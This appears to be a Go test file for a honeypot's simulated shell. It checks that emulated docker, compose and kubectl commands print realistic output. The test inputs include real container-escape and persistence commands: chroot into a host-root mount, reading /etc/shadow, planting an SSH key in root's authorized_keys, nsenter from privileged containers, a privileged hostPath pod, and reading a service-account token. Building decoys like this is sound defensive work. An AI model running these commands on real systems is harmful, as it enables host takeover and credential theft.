package sys

import (
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

func (b *seat) lacks(line string, bad ...string) {
	b.t.Helper()
	got := b.run(line)
	for _, x := range bad {
		if strings.Contains(got, x) {
			b.t.Errorf("%s: printed %q in\n%s", line, x, got)
		}
	}
}

// wants fails unless line prints exactly want.
func (b *seat) wants(line, want string) {
	b.t.Helper()
	if got := b.run(line); got != want {
		b.t.Errorf("%s:\n got %q\nwant %q", line, got, want)
	}
}

func TestContainersAreMachinesOfTheirOwn(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	host := b.run("hostname")
	b.has("docker run --rm alpine cat /etc/os-release", "ID=alpine", "Alpine Linux v3.")
	b.has("docker run --rm ubuntu:24.04 cat /etc/os-release", "ID=ubuntu")
	b.wants("docker run --rm alpine ls -a /.dockerenv", "/.dockerenv\n")
	b.wants("docker run --rm alpine cat /proc/self/cgroup /proc/1/cgroup", "0::/\n0::/\n")
	b.wants("docker run --rm --name c1 -h inner alpine hostname", "inner\n")
	b.lacks("docker run --rm alpine sh -c 'hostname; cat /etc/hostname /etc/passwd; ls / /home /root; ps'", host, "ubuntu", "raid", "dockerd", "containerd")
	b.has("docker run --rm alpine ps", "PID", "ps")
	b.has("docker run --rm alpine ip a", "eth0", "172.17.0.")
	b.has("docker run --rm distroless/static sh; echo $?", "not found in $PATH", "127")
	b.wants("docker run --rm -e A=b -w /srv alpine sh -c 'echo $A $PWD'", "b /srv\n")
	b.lacks("docker ps -a", "alpine", "ubuntu")

	// what is written inside stays there, and lasts
	b.run("docker run -d --name keep alpine sleep 1000")
	b.run("docker exec keep sh -c 'echo secret > /tmp/x'")
	b.wants("docker exec keep cat /tmp/x", "secret\n")
	b.wants("cat /tmp/x 2>&1", "cat: /tmp/x: No such file or directory\n")
	b.has("docker ps", "keep", "sleep 1000", "Up ")
	b.has("ps aux", "sleep 1000", "containerd-shim-runc-v2 -namespace moby -id")
	b.run("echo out > /tmp/y; docker cp /tmp/y keep:/etc/y")
	b.wants("docker exec keep cat /etc/y", "out\n")
	b.run("docker cp keep:/tmp/x /root/x")
	b.wants("cat /root/x", "secret\n")
	b.has("docker inspect keep", `"Status": "running"`, `"IPAddress": "172.17.0.`)
	b.has("docker rm keep; docker rm -f keep; docker ps -a | grep -c keep", "container is running", "0")
}

func TestContainerEscapes(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	host := strings.TrimSpace(b.run("hostname"))
	b.has("docker run --rm alpine chroot /mnt sh; echo $?", "failed to run command", "127")
	b.has("docker run --rm alpine nsenter -t 1 -m sh; echo $?", "Operation not permitted")
	b.has("docker run --rm alpine mount /dev/md0 /mnt; echo $?", "mount: permission denied (are you root?)\n1\n")
	b.has("docker run --rm ubuntu mount /dev/md0 /mnt; echo $?", "mount: /mnt: permission denied.", "32\n")

	b.wants("docker run --rm -v /:/host alpine chroot /host hostname", host+"\n")
	b.has("docker run --rm -v /:/host alpine sh -c 'cat /host/etc/shadow | head -1'", "root:")
	b.run("docker run --rm -v /:/host alpine sh -c 'mkdir -p /host/root/.ssh; echo ssh-rsa AAAA evil >> /host/root/.ssh/authorized_keys'")
	b.has("cat /root/.ssh/authorized_keys", "ssh-rsa AAAA evil")
	b.run("docker run --rm -v /etc:/e alpine rm /e/motd; docker run --rm --mount type=bind,source=/etc,target=/e alpine touch /e/new")
	b.has("ls /etc/motd /etc/new 2>&1", "cannot access '/etc/motd'", "/etc/new")
	b.wants("docker run --rm --privileged --pid=host alpine nsenter -t 1 -m -u -n -i hostname", host+"\n")
	b.has("docker run --rm --privileged ubuntu sh -c 'mkdir -p /mnt/h; mount $(findmnt -no SOURCE / 2>/dev/null || true) /mnt/h 2>/dev/null; mount /dev/md0 /mnt/h; cat /mnt/h/etc/hostname'", host)
	b.has("docker run --rm -v /var/run/docker.sock:/var/run/docker.sock docker docker ps", "CONTAINER ID", "vllm")
	b.has("docker run --rm docker docker ps", "Cannot connect to the Docker daemon")
	b.has("docker run --rm --pid=host alpine ps", "dockerd")
	if len(b.events(Container)) == 0 {
		t.Error("nothing was recorded")
	}
}

func TestDetachedContainersReturnAtOnce(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	at := time.Now()
	b.has("docker run -d --name slow -v /:/m alpine sh -c 'echo started; sleep 40; echo late'")
	b.run("docker run -d --name quick alpine sh -c 'echo gone; exit 3'")
	b.run("docker run -dit --name idle ubuntu; docker run -d --name web -p 8088:80 nginx")
	if d := time.Since(at); d > raced.Limit(5*time.Second) {
		t.Errorf("took %s", d)
	}
	b.has("docker ps", "slow", "idle", "web", "0.0.0.0:8088->80/tcp")
	b.lacks("docker ps", "quick")
	b.has("docker ps -a", "Exited (3)")
	b.wants("docker logs quick; docker logs slow", "gone\nstarted\n")
	b.wants("docker wait quick", "3\n")
	b.has("docker restart quick; docker stop web; docker ps -a", "Exited (3)", "Exited (0)")
	b.run("docker rename idle busy; docker commit busy mine:1")
	b.has("docker ps; docker images", "busy", "mine")
	b.has("docker rm -f slow quick busy web")
}

func TestDockerBuildAndCompose(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	b.has("mkdir /b; cd /b; docker build -t x .", "failed to read dockerfile")
	b.has("cd /b; printf 'FROM alpine\\nCOPY a.sh /a.sh\\nRUN echo building; ls /a.sh\\n' > Dockerfile; docker build -t x .", `"/a.sh": not found`)
	b.has("cd /b; echo hi > a.sh; docker build -t x .; docker images", "] RUN echo building", " building", " /a.sh", "naming to docker.io/library/x:latest")
	b.has("cd /b; printf 'services:\\n  app:\\n    image: alpine\\n    command: [\"sleep\",\"900\"]\\n    volumes: [\"/:/h\"]\\n' > compose.yaml; docker compose up -d; docker ps", "Container b-app-1  Started", "b-app-1")
	b.has("cd /b; docker exec b-app-1 ls /h/b", "compose.yaml")
	b.has("cd /b; docker compose down; docker ps -a | grep -c b-app", "Removed", "0")
}

func TestPodsAreContainersToo(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	host := strings.TrimSpace(b.run("hostname"))
	b.has("kubectl run p1 --image=alpine -- sleep 900; kubectl get pods -o wide", "pod/p1 created", "Running", host)
	b.wants("kubectl exec p1 -- hostname", "p1\n")
	b.has("kubectl exec p1 -- cat /etc/os-release /var/run/secrets/kubernetes.io/serviceaccount/token", "ID=alpine", "eyJ")
	b.has("kubectl run p2 --rm -i --image=alpine --restart=Never -- id", "uid=0(root)", `pod "p2" deleted`)
	const y = "apiVersion: v1\\nkind: Pod\\nmetadata: {name: esc}\\nspec:\\n  hostPID: true\\n  containers:\\n  - name: c\\n    image: ubuntu\\n    command: [sleep, \"900\"]\\n    securityContext: {privileged: true}\\n    volumeMounts: [{name: r, mountPath: /host}]\\n  volumes: [{name: r, hostPath: {path: /}}]\\n"
	b.has("printf '"+y+"' | kubectl apply -f -; printf '"+y+"' | kubectl apply -f -", "pod/esc created", "pod/esc configured")
	b.wants("kubectl exec esc -- chroot /host hostname", host+"\n")
	b.wants("kubectl exec esc -- nsenter --target 1 --mount --uts --ipc --net --pid -- hostname", host+"\n")
	b.has("kubectl create deployment web --image=nginx --replicas=2; kubectl get deploy,pods", "deployment.apps/web created", "2/2", "pod/web-")
	b.has("kubectl exec deploy/web -- cat /etc/os-release", "debian")
	b.has("kubectl create secret generic s --from-literal=a=b; kubectl get secret s -o jsonpath={.data.a}", "secret/s created", "Yg==")
	b.has("kubectl delete deploy web; kubectl delete pod esc p1; kubectl get pods", `deployment.apps "web" deleted`, "No resources found")
	b.has("kubectl delete pod -n kube-system $(kubectl get pods -n kube-system -o name | grep coredns | head -1 | cut -d/ -f2); kubectl get pods -A | grep -c coredns", "deleted", "1")
}
